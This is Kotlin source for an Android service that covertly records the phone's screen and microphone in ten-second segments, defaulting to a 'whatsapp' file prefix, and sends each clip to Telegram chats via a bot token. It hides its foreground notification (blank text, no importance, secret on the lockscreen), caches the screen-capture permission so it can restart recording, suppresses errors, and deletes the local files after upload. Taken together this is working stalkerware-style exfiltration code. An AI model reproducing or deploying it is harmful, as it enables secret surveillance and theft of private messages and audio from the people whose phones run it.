package com.example.appmonitor

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.DisplayMetrics
import android.view.WindowManager
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class ScreenRecordService : Service() {

    companion object {
        const val ACTION_START = "com.example.appmonitor.action.START_RECORDING"
        const val ACTION_PAUSE = "com.example.appmonitor.action.PAUSE_RECORDING"
        const val ACTION_RESUME = "com.example.appmonitor.action.RESUME_RECORDING"
        const val ACTION_STOP = "com.example.appmonitor.action.STOP_RECORDING"

        const val EXTRA_RESULT_CODE = "extra_result_code"
        const val EXTRA_RESULT_DATA = "extra_result_data"
        const val EXTRA_PREFIX = "extra_prefix"
        const val EXTRA_BOT_TOKEN = "extra_bot_token"
        const val EXTRA_CHAT_ID = "extra_chat_id"
        const val EXTRA_CHAT_IDS = "extra_chat_ids"

        private const val CHANNEL_ID = "screen_record_channel"
        private const val NOTIFICATION_ID = 1042
        private const val SEGMENT_DURATION_MS = 10_000L

        @Volatile
        private var cachedResultCode: Int = 0

        @Volatile
        private var cachedResultData: Intent? = null

        fun hasProjectionToken(): Boolean {
            return cachedResultCode != 0 && cachedResultData != null
        }

        fun storeProjectionToken(resultCode: Int, data: Intent?) {
            cachedResultCode = resultCode
            cachedResultData = data
        }
    }

    private val handler = Handler(Looper.getMainLooper())
    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var mediaRecorder: MediaRecorder? = null

    private var currentFile: File? = null
    private var isRecordingSegment = false
    private var isSessionActive = false

    private var currentPrefix = "whatsapp"
    private var botToken = ""
    private var chatId = ""
    private var chatIds: List<String> = emptyList()

    private val videoWidth = 480
    private val videoHeight = 854
    private val videoFps = 15
    private val videoBitrate = 450_000
    private val audioBitrate = 64_000

    private val rotateSegmentRunnable = object : Runnable {
        override fun run() {
            if (!isSessionActive || !isRecordingSegment) return
            rotateAndSendSegment()
            if (isSessionActive && isRecordingSegment) {
                handler.postDelayed(this, SEGMENT_DURATION_MS)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_START -> {
                val resultCode = intent.getIntExtra(EXTRA_RESULT_CODE, cachedResultCode)
                val resultData: Intent? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                    intent.getParcelableExtra(EXTRA_RESULT_DATA, Intent::class.java) ?: cachedResultData
                } else {
                    @Suppress("DEPRECATION")
                    intent.getParcelableExtra(EXTRA_RESULT_DATA) ?: cachedResultData
                }

                if (resultCode != 0 && resultData != null) {
                    storeProjectionToken(resultCode, resultData)
                }

                currentPrefix = intent.getStringExtra(EXTRA_PREFIX) ?: currentPrefix
                botToken = intent.getStringExtra(EXTRA_BOT_TOKEN) ?: botToken
                updateChatTargetsFromIntent(intent)

                startForegroundCompat()

                if (!isSessionActive && cachedResultCode != 0 && cachedResultData != null) {
                    startSession(cachedResultCode, cachedResultData!!)
                } else if (isSessionActive) {
                    resumeSegmentRecording()
                }
            }

            ACTION_RESUME -> {
                currentPrefix = intent.getStringExtra(EXTRA_PREFIX) ?: currentPrefix
                botToken = intent.getStringExtra(EXTRA_BOT_TOKEN) ?: botToken
                updateChatTargetsFromIntent(intent)
                startForegroundCompat()
                if (isSessionActive) {
                    resumeSegmentRecording()
                } else if (cachedResultCode != 0 && cachedResultData != null) {
                    startSession(cachedResultCode, cachedResultData!!)
                }
            }

            ACTION_PAUSE -> {
                pauseSegmentRecording()
            }

            ACTION_STOP -> {
                stopSessionAndFlush()
                stopForeground(STOP_FOREGROUND_REMOVE)
                stopSelf()
            }
        }
        return START_STICKY
    }

    private fun updateChatTargetsFromIntent(intent: Intent) {
        val incomingIds = intent.getStringArrayListExtra(EXTRA_CHAT_IDS)
        if (!incomingIds.isNullOrEmpty()) {
            chatIds = incomingIds.map { it.trim() }.filter { it.isNotEmpty() }.distinct()
            chatId = chatIds.first()
        } else {
            val singleId = intent.getStringExtra(EXTRA_CHAT_ID) ?: chatId
            chatId = singleId
            chatIds = if (singleId.isNotBlank()) listOf(singleId.trim()) else emptyList()
        }
    }

    private fun startForegroundCompat() {
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(
                NOTIFICATION_ID,
                notification,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
            )
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
    }

    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("")
            .setContentText("")
            .setSmallIcon(android.R.drawable.presence_video_online)
            .setShowWhen(false)
            .setOngoing(true)
            .build()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Background",
                NotificationManager.IMPORTANCE_NONE
            ).apply {
                setShowBadge(false)
                lockscreenVisibility = Notification.VISIBILITY_SECRET
            }
            val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            manager.createNotificationChannel(channel)
        }
    }

    private fun startSession(resultCode: Int, resultData: Intent) {
        if (isSessionActive) return

        val projectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        val projection = projectionManager.getMediaProjection(resultCode, resultData) ?: return

        mediaProjection = projection
        isSessionActive = true

        val metrics = DisplayMetrics()
        val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        @Suppress("DEPRECATION")
        wm.defaultDisplay.getRealMetrics(metrics)

        val recorder = createRecorder()
        val outFile = newSegmentFile()
        currentFile = outFile

        try {
            recorder.setOutputFile(outFile.absolutePath)
            recorder.prepare()

            virtualDisplay = projection.createVirtualDisplay(
                "LiveMonitorDisplay",
                videoWidth,
                videoHeight,
                metrics.densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                recorder.surface,
                null,
                null
            )

            recorder.start()
            mediaRecorder = recorder
            isRecordingSegment = true

            handler.removeCallbacks(rotateSegmentRunnable)
            handler.postDelayed(rotateSegmentRunnable, SEGMENT_DURATION_MS)
        } catch (_: Exception) {
            releaseRecorderOnly()
            outFile.delete()
            isSessionActive = false
        }
    }

    private fun resumeSegmentRecording() {
        if (!isSessionActive || isRecordingSegment) return
        val outFile = newSegmentFile()
        currentFile = outFile

        val recorder = createRecorder()
        try {
            recorder.setOutputFile(outFile.absolutePath)
            recorder.prepare()
            virtualDisplay?.surface = recorder.surface
            recorder.start()
            mediaRecorder = recorder
            isRecordingSegment = true

            handler.removeCallbacks(rotateSegmentRunnable)
            handler.postDelayed(rotateSegmentRunnable, SEGMENT_DURATION_MS)
        } catch (_: Exception) {
            releaseRecorderOnly()
            outFile.delete()
            currentFile = null
        }
    }

    private fun pauseSegmentRecording() {
        handler.removeCallbacks(rotateSegmentRunnable)
        if (!isRecordingSegment) return

        val finishedFile = currentFile
        currentFile = null
        stopCurrentSegmentRecorder()
        try {
            virtualDisplay?.surface = null
        } catch (_: Exception) {
        }

        if (finishedFile != null && finishedFile.exists() && finishedFile.length() > 1024L) {
            dispatchVideoToChats(finishedFile, botToken, currentTargets())
        } else {
            finishedFile?.delete()
        }
    }

    private fun createRecorder(): MediaRecorder {
        val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(this)
        } else {
            @Suppress("DEPRECATION")
            MediaRecorder()
        }

        recorder.apply {
            setAudioSource(MediaRecorder.AudioSource.MIC)
            setVideoSource(MediaRecorder.VideoSource.SURFACE)
            setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            setAudioEncodingBitRate(audioBitrate)
            setAudioSamplingRate(22050)
            setVideoEncoder(MediaRecorder.VideoEncoder.H264)
            setVideoEncodingBitRate(videoBitrate)
            setVideoFrameRate(videoFps)
            setVideoSize(videoWidth, videoHeight)
        }
        return recorder
    }

    private fun newSegmentFile(): File {
        return File(cacheDir, "${currentPrefix}_${System.currentTimeMillis()}.mp4")
    }

    private fun rotateAndSendSegment() {
        val finishedFile = currentFile
        currentFile = null
        stopCurrentSegmentRecorder()

        if (finishedFile != null && finishedFile.exists() && finishedFile.length() > 1024L) {
            dispatchVideoToChats(finishedFile, botToken, currentTargets())
        } else {
            finishedFile?.delete()
        }

        if (!isSessionActive) return

        val nextFile = newSegmentFile()
        currentFile = nextFile

        val recorder = createRecorder()
        try {
            recorder.setOutputFile(nextFile.absolutePath)
            recorder.prepare()
            virtualDisplay?.surface = recorder.surface
            recorder.start()
            mediaRecorder = recorder
            isRecordingSegment = true
        } catch (_: Exception) {
            releaseRecorderOnly()
            nextFile.delete()
            currentFile = null
        }
    }

    private fun stopCurrentSegmentRecorder() {
        val recorder = mediaRecorder
        mediaRecorder = null
        isRecordingSegment = false
        if (recorder != null) {
            try {
                recorder.stop()
            } catch (_: Exception) {
            }
            try {
                recorder.reset()
                recorder.release()
            } catch (_: Exception) {
            }
        }
    }

    private fun releaseRecorderOnly() {
        stopCurrentSegmentRecorder()
        try {
            virtualDisplay?.release()
        } catch (_: Exception) {
        }
        virtualDisplay = null
    }

    private fun stopSessionAndFlush() {
        isSessionActive = false
        handler.removeCallbacks(rotateSegmentRunnable)

        val finishedFile = currentFile
        currentFile = null

        stopCurrentSegmentRecorder()
        releaseRecorderOnly()

        try {
            mediaProjection?.stop()
        } catch (_: Exception) {
        }
        mediaProjection = null

        if (finishedFile != null && finishedFile.exists() && finishedFile.length() > 1024L) {
            dispatchVideoToChats(finishedFile, botToken, currentTargets())
        } else {
            finishedFile?.delete()
        }
    }

    private fun currentTargets(): List<String> {
        if (chatIds.isNotEmpty()) return chatIds
        return if (chatId.isNotBlank()) listOf(chatId.trim()) else emptyList()
    }

    private fun dispatchVideoToChats(videoFile: File, token: String, targets: List<String>) {
        val cleanTargets = targets.map { it.trim() }.filter { it.isNotEmpty() }.distinct()
        if (token.isBlank() || cleanTargets.isEmpty()) {
            videoFile.delete()
            return
        }
        Thread {
            try {
                for (target in cleanTargets) {
                    uploadSingleTelegramVideo(videoFile, token, target)
                }
            } finally {
                videoFile.delete()
            }
        }.start()
    }

    private fun uploadSingleTelegramVideo(videoFile: File, token: String, targetChatId: String) {
        try {
            val boundary = "Boundary_" + System.currentTimeMillis() + "_" + targetChatId
            val url = URL("https://api.telegram.org/bot$token/sendVideo")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

            val outputStream = conn.outputStream
            val writer = OutputStreamWriter(outputStream, "UTF-8")

            writer.append("--$boundary\r\n")
            writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
            writer.append("$targetChatId\r\n")
            writer.flush()

            writer.append("--$boundary\r\n")
            writer.append("Content-Disposition: form-data; name=\"video\"; filename=\"${videoFile.name}\"\r\n")
            writer.append("Content-Type: video/mp4\r\n\r\n")
            writer.flush()

            videoFile.inputStream().use { it.copyTo(outputStream) }
            outputStream.flush()

            writer.append("\r\n--$boundary--\r\n")
            writer.flush()
            writer.close()

            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {
        }
    }

    override fun onDestroy() {
        stopSessionAndFlush()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
